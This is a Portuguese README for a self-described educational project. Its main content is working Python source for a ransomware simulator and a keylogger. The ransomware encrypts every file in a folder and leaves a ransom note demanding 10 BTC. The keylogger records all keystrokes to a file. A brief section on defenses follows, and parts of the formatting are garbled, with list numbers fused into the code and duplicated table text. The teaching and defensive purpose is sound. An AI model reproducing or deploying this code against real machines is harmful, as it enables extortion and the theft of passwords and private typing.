# Simulando-comportamento-de-Maweres-com-Python---Educativo-.
 Projeto prático utilizando Python, simulando o comportamento de malwares em um ambiente seguro.
 Conteúdo é estritamente educacional
Este é um excelente exercício para entender a mecânica por trás das ameaças cibernéticas. Como diz o ditado: "Para vencer seu inimigo, você deve conhecê-lo". Implementar essas ferramentas em um ambiente controlado (como uma Máquina Virtual ou uma pasta isolada) é a melhor forma de visualizar como as defesas modernas operam.

1. Ransomware Simulado (Criptografia de Arquivos)
O objetivo aqui é demonstrar a criptografia simétrica. Utilizaremos a biblioteca cryptography, que é o padrão da indústria para manipulação de dados em Python.
Preparação do Ambiente
Bash
pip install cryptography
O Código (ransomware.py)
import os
from cryptography.fernet import Fernet

# 1. Geração e Carregamento da Chave
def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)

def load_key():
    return open("secret.key", "rb").read()

# 2. Funções de Criptografia e Descriptografia
def encrypt_files(target_dir, key):
    f = Fernet(key)
    for file in os.listdir(target_dir):
        if file == "ransomware.py" or file == "secret.key" or file == "README.txt":
            continue
        path = os.path.join(target_dir, file)
        if os.path.isfile(path):
            with open(path, "rb") as file_data:
                encrypted_data = f.encrypt(file_data.read())
            with open(path, "wb") as file_data:
                file_data.write(encrypted_data)
    
    # Gerar a mensagem de resgate
    with open(f"{target_dir}/README.txt", "w") as note:
        note.write("Seus arquivos foram criptografados! Pague 10 BTC para recuperá-los.")

def decrypt_files(target_dir, key):
    f = Fernet(key)
    for file in os.listdir(target_dir):
        path = os.path.join(target_dir, file)
        if os.path.isfile(path) and file != "README.txt":
            with open(path, "rb") as file_data:
                decrypted_data = f.decrypt(file_data.read())
            with open(path, "wb") as file_data:
                file_data.write(decrypted_data)

# Exemplo de uso (CUIDADO: Use uma pasta de teste)
# generate_key()
# key = load_key()
# encrypt_files("./pasta_teste", key)

2. 2 -Keylogger Simulado (Captura de Teclas)
3. Preparação do Ambiente
4. pip install pynput
5. O Código - keylogger.py
6. PYTHON
7. from pynput.keyboard import Key, Listener
import logging

# Configuração do log para salvar em arquivo .txt
log_dir = ""
logging.basicConfig(filename=(log_dir + "keylog.txt"), 
                    level=logging.DEBUG, 
                    format='%(asctime)s: %(message)s')

def on_press(key):
    logging.info(str(key))

# Listener que monitora as teclas em tempo real
with Listener(on_press=on_press) as listener:
    listener.join()
    REFLEXÃO SOBRE DEFESA E PROTEÇÃO 
Agora que vimos como é fácil "quebrar" algo com poucas linhas de código, como nos protegemos?

CAMADAS DE PROTEÇÃO 
Antivírus/EDR:
Utilizam assinaturas (hashes de arquivos conhecidos) e heurística (comportamento suspeito, como um script tentando criptografar 100 arquivos em 1 segundo).

Firewall:
Bloqueia a "exfiltração" de dados. O Keylogger não conseguiria enviar o .txt se o firewall bloquear conexões de saída não autorizadas.
MedidaDescriçãoAntivírus/EDRUtilizam assinaturas (hashes de arquivos conhecidos) e heurística (comportamento suspeito, como um script tentando criptografar 100 arquivos em 1 segundo).FirewallBloqueia a "exfiltração" de dados. O Keylogger não conseguiria enviar o .txt se o firewall bloquear conexões de saída não autorizadas.

Sandboxing:
Executar arquivos suspeitos em um ambiente isolado para ver o que eles fazem antes de permitir o acesso ao sistema real.

Backups (3-2-1):
A única defesa 100% eficaz contra Ransomware. Se você tem o backup offline, o resgate se torna irrelevante.Conscientização do Usuário
CONSCIENTIZAÇÃO DO USUÁRIO :
A engenharia social é o vetor número um. Nenhum firewall impede um usuário de clicar em fatura_atrasada.exe. O treinamento para identificar phishing e a política de Menor Privilégio (não rodar scripts como Administrador) são cruciais.
